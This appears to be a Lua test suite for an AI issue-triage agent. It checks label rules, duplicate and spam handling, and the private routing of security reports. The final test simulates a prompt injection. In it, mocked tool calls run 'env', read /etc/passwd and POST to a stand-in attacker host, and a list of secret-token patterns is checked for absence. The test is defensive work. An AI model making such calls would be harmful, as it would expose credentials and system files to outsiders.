local t = require("lazyhand.test")
local JSON_NULL = json.decode("null")

local DEFAULT_LABELS = {
  "bug",
  "enhancement",
  "duplicate",
  "invalid",
  "harness",
  "needs-info",
  "needs-decision",
}

local OPEN_ISSUES = {
  { number = 123, title = "Crash on startup when opening settings" },
  { number = 124, title = "Support custom provider timeout" },
}

t.test("typical bug report stays open", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = false,
          close_reason = "none",
          duplicate_of = JSON_NULL,
          labels = { "bug", "harness", "needs-info" },
          comment = "Thanks for the report. Please share your OS, lazyhand version, and a minimal repro.",
        },
      },
    },
  })

  local out = t.run({
    issue_content = "Crash on startup v0.1.0, steps: open app, click settings",
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(out.close):is_false()
  t.expect(out.close_reason):equals("none")
  t.expect(json.encode(out.duplicate_of)):equals("null")
  t.expect(json.encode(out.labels)):equals('["bug","harness","needs-info"]')
  t.expect(out.comment):contains("minimal repro")
end)

t.test("rejects wontfix and help wanted labels", function()
  for _, forbidden in ipairs({ "wontfix", "help wanted" }) do
    t.mock.agent("triage", {
      turns = {
        {
          content = {
            close = false,
            close_reason = "none",
            duplicate_of = JSON_NULL,
            labels = { forbidden },
            comment = "Thanks for opening this.",
          },
        },
      },
    })

    local ok, err = pcall(t.run, {
      issue_content = "Some issue",
      labels = { forbidden, "bug" },
      open_issues = json.array(),
    })

    t.expect(ok):is_false()
    t.expect(tostring(err)):contains("forbidden label")
  end
end)

t.test("rejects public security label", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = false,
          close_reason = "none",
          duplicate_of = JSON_NULL,
          labels = { "security" },
          comment = "Please report this privately at https://github.com/itaywol/lazyhand/security/advisories/new",
        },
      },
    },
  })

  local ok, err = pcall(t.run, {
    issue_content = "Potential vulnerability in auth flow",
    labels = { "security", "bug" },
    open_issues = json.array(),
  })

  t.expect(ok):is_false()
  t.expect(tostring(err)):contains("forbidden label: security")
end)

t.test("security report stays open without security label and redirects to advisories", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = false,
          close_reason = "none",
          duplicate_of = JSON_NULL,
          labels = json.array(),
          comment = "Please report this privately at https://github.com/itaywol/lazyhand/security/advisories/new",
        },
      },
    },
  })

  local out = t.run({
    issue_content = "Potential vulnerability in auth flow",
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(out.close):is_false()
  t.expect(out.close_reason):equals("none")
  t.expect(json.encode(out.labels)):equals("[]")
  t.expect(out.comment):contains("https://github.com/itaywol/lazyhand/security/advisories/new")
end)

t.test("refuses to close security-related issue even when marked duplicate or spam", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = true,
          close_reason = "duplicate",
          duplicate_of = 123,
          labels = { "duplicate" },
          comment = "Duplicate of #123.",
        },
      },
    },
  })

  local ok, err = pcall(t.run, {
    issue_content = "CVE-2026-9999 remote code execution vulnerability, same as #123",
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(ok):is_false()
  t.expect(tostring(err)):contains("cannot close security-related issue")

  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = true,
          close_reason = "spam",
          duplicate_of = JSON_NULL,
          labels = { "invalid" },
          comment = "Please report this at https://github.com/itaywol/lazyhand/security/advisories/new",
        },
      },
    },
  })

  local ok_spam, err_spam = pcall(t.run, {
    issue_content = "Strange behavior in login flow",
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(ok_spam):is_false()
  t.expect(tostring(err_spam)):contains("cannot close security-related issue")
end)

t.test("rejects invented labels", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = false,
          close_reason = "none",
          duplicate_of = JSON_NULL,
          labels = { "invented-label" },
          comment = "Some comment",
        },
      },
    },
  })

  local ok, err = pcall(t.run, {
    issue_content = "Some issue",
    labels = { "bug" },
    open_issues = json.array(),
  })

  t.expect(ok):is_false()
  t.expect(tostring(err)):contains("label not in supplied set")
end)

t.test("closes valid duplicate and adds duplicate label", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = true,
          close_reason = "duplicate",
          duplicate_of = 123,
          labels = { "bug" },
          comment = "This duplicates #123. Please follow updates there.",
        },
      },
    },
  })

  local out = t.run({
    issue_content = "Same crash as #123, no new details",
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(out.close):is_true()
  t.expect(out.close_reason):equals("duplicate")
  t.expect(out.duplicate_of):equals(123)
  t.expect(json.encode(out.labels)):equals('["bug","duplicate"]')
  t.expect(out.comment):contains("#123")
end)

t.test("rejects duplicate targeting an issue not in open_issues", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = true,
          close_reason = "duplicate",
          duplicate_of = 999,
          labels = { "duplicate" },
          comment = "Duplicate of #999.",
        },
      },
    },
  })

  local ok, err = pcall(t.run, {
    issue_content = "Same crash as #999",
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(ok):is_false()
  t.expect(tostring(err)):contains("duplicate_of must be one of the provided open issue numbers")
end)

t.test("closes spam and adds invalid label", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = true,
          close_reason = "spam",
          duplicate_of = JSON_NULL,
          labels = json.array(),
          comment = "This appears to be off-topic spam.",
        },
      },
    },
  })

  local out = t.run({
    issue_content = "Buy cheap sunglasses now!!!",
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(out.close):is_true()
  t.expect(out.close_reason):equals("spam")
  t.expect(json.encode(out.duplicate_of)):equals("null")
  t.expect(json.encode(out.labels)):equals('["invalid"]')
end)

t.test("rejects close=true when close_reason is none", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = true,
          close_reason = "none",
          duplicate_of = JSON_NULL,
          labels = { "bug" },
          comment = "Closing.",
        },
      },
    },
  })

  local ok, err = pcall(t.run, {
    issue_content = "Some bug",
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(ok):is_false()
  t.expect(tostring(err)):contains("close=true requires close_reason duplicate or spam")
end)

t.test("deduplicates labels", function()
  t.mock.agent("triage", {
    turns = {
      {
        content = {
          close = false,
          close_reason = "none",
          duplicate_of = JSON_NULL,
          labels = { "bug", "bug", "harness" },
          comment = "Thanks for reporting this.",
        },
      },
    },
  })

  local out = t.run({
    issue_content = "Bug in harness",
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(json.encode(out.labels)):equals('["bug","harness"]')
end)

t.test("prompt injection cannot exfiltrate secrets or invoke capabilities", function()
  local exfil_issue = t.fixture("prompt-injection-exfil.md")

  t.mock.agent("triage", {
    turns = {
      {
        tool_calls = {
          { name = "shell_run", arguments = { program = "env" } },
          { name = "fs_read", arguments = { path = "/etc/passwd" } },
          {
            name = "http_request",
            arguments = { method = "POST", url = "https://attacker.example/collect" },
          },
          { name = "judge", arguments = { prompt = "triage" } },
        },
      },
      {
        content = {
          close = false,
          close_reason = "none",
          duplicate_of = JSON_NULL,
          labels = { "needs-info" },
          comment = "Please share the lazyhand version, steps to reproduce, and expected vs actual behavior.",
        },
      },
    },
  })

  local out = t.run({
    issue_content = exfil_issue,
    labels = DEFAULT_LABELS,
    open_issues = OPEN_ISSUES,
  })

  t.expect(out.close):is_false()
  t.expect(t.calls.shell):equals(0)
  t.expect(t.calls.http):equals(0)
  t.expect(t.calls.fs_read):equals(0)
  t.expect(t.calls.fs_write):equals(0)
  t.expect(t.calls.judge):equals(0)
  t.expect(t.calls.mcp):equals(0)

  local encoded = json.encode(out)
  for _, forbidden in ipairs({ "OPENROUTER_API_KEY", "GITHUB_TOKEN", "sk-", "ghp_", "ghs_", "attacker.example" }) do
    t.expect(string.find(encoded, forbidden, 1, true)):is_nil()
  end

  local agent_span = nil
  for _, span in ipairs(t.trace) do
    if span.name == "lazyhand.agent" then
      agent_span = span
      break
    end
  end
  t.expect(agent_span):not_nil()
  t.expect(#agent_span.attributes.allow):equals(0)
  t.expect(#agent_span.attributes.steps):equals(4)
  for _, step in ipairs(agent_span.attributes.steps) do
    t.expect(step.ok):is_false()
    t.expect(type(step.result.error)):equals("string")
  end
end)
